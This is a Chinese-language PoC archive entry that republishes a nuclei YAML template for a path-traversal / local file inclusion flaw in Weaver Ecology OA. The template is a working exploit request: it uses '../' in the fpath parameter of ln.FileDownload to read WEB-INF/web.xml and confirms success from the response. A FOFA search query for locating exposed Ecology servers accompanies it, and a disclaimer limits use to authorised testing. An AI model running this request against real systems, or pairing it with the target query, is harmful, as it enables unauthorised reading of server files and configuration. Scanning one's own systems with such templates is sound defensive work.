---
title: 'ecology-filedownload-directory-traversal: Ecology - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ecology
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-filedownload-directory-traversal.yaml
biupoc_url: https://poc.biu.life/ti/f7OupyDG5Gni6Y5alI34q_bYMY6Nc7OQfjC3lefKs4WQ7Car4dZ94_aWXBlkUziLKV-SGOuCM0wDAtFJ1hpY_u4GtReFPrbt4l2wY1EyyCTJTtLC1HtkTeZI3g
references:
- https://www.cnblogs.com/pursue-security/p/17677229.html
- https://qkl.seebug.org/vuldb/ssvid-99409
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-filedownload-directory-traversal.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/medium/ecology-filedownload-directory-traversal.yaml
- https://github.com/myh0st/scripts/blob/master/poc-yaml-ecology-filedownload-directory-traversal.py
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
---

# ecology-filedownload-directory-traversal: Ecology - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/f7OupyDG5Gni6Y5alI34q_bYMY6Nc7OQfjC3lefKs4WQ7Car4dZ94_aWXBlkUziLKV-SGOuCM0wDAtFJ1hpY_u4GtReFPrbt4l2wY1EyyCTJTtLC1HtkTeZI3g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ecology
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ecology is vulnerable to local file inclusion.

## PoC

```yaml
id: ecology-filedownload-directory-traversal

info:
  name: Ecology - Local File Inclusion
  author: princechaddha
  severity: high
  description: Ecology is vulnerable to local file inclusion.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 1
    fofa-query: app="泛微-协同办公OA"
  tags: ecology,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/weaver/ln.FileDownload?fpath=../ecology/WEB-INF/web.xml"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "<url-pattern>/weaver/"
        part: body
# digest: 4b0a004830460221009e77b944f4b8c13b38845453090f4bacfba7170a931b83f527d9bc7687839436022100c0e6ed23f40154a546981f2d7adbd4e9dc87033d72aeecfb1c784fe8bb81df1f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-filedownload-directory-traversal-ecology-local-file-inclusion.yaml`](../../pocs/2025/2025_ecology-filedownload-directory-traversal-ecology-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-filedownload-directory-traversal.yaml
- https://www.cnblogs.com/pursue-security/p/17677229.html
- https://qkl.seebug.org/vuldb/ssvid-99409
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/ecology-filedownload-directory-traversal.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/medium/ecology-filedownload-directory-traversal.yaml
- https://github.com/myh0st/scripts/blob/master/poc-yaml-ecology-filedownload-directory-traversal.py
- https://peiqi.wgpsec.org/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20jqueryFileTree.jsp%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html
- https://rivers.chaitin.cn/blog/cqli76h0lnec5jjug6hg
